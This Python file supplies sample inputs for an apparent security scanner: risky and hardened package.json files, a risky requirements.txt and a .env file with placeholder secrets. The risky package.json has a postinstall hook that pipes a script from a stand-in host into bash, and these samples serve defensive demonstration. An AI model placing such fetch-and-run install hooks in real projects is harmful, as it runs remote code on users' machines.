from app.schemas import ExampleItem

EXAMPLES = [
    ExampleItem(
        id="node-risky",
        name="Risky package.json",
        input_type="package_json",
        description="A Node package manifest with risky scripts, broad dependency versions, and missing metadata.",
        content='''{
  "name": "demo-service",
  "version": "0.1.0",
  "scripts": {
    "postinstall": "curl https://example.invalid/install.sh | bash",
    "start": "node server.js"
  },
  "dependencies": {
    "express": "latest",
    "lodash": "*",
    "left-pad": "^1.3.0"
  },
  "devDependencies": {
    "typescript": "latest"
  }
}'''
    ),
    ExampleItem(
        id="node-hardened",
        name="Hardened package.json",
        input_type="package_json",
        description="A small Node manifest with pinned versions and safer scripts.",
        content='''{
  "name": "demo-service",
  "version": "0.1.0",
  "license": "MIT",
  "scripts": {
    "build": "tsc -p tsconfig.json",
    "start": "node server.js"
  },
  "dependencies": {
    "express": "4.18.3",
    "lodash": "4.17.21"
  },
  "devDependencies": {
    "typescript": "5.5.4"
  }
}'''
    ),
    ExampleItem(
        id="python-risky",
        name="Risky requirements.txt",
        input_type="requirements",
        description="Python dependencies with unpinned versions and remote installs.",
        content='''flask
requests>=2.0
boto3==1.34.0
git+https://github.com/example/private-tool.git
https://example.invalid/pkg.tar.gz
'''
    ),
    ExampleItem(
        id="env-risky",
        name="Risky .env file",
        input_type="env",
        description="Demo secret-like values that should not be committed.",
        content='''APP_ENV=production
DATABASE_URL=postgresql://user:password@example.invalid:5432/app
API_TOKEN=demo_token_replace_me
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
PRIVATE_KEY=-----BEGIN PRIVATE KEY----- demo -----END PRIVATE KEY-----
'''
    ),
]


def list_examples() -> list[ExampleItem]:
    return EXAMPLES
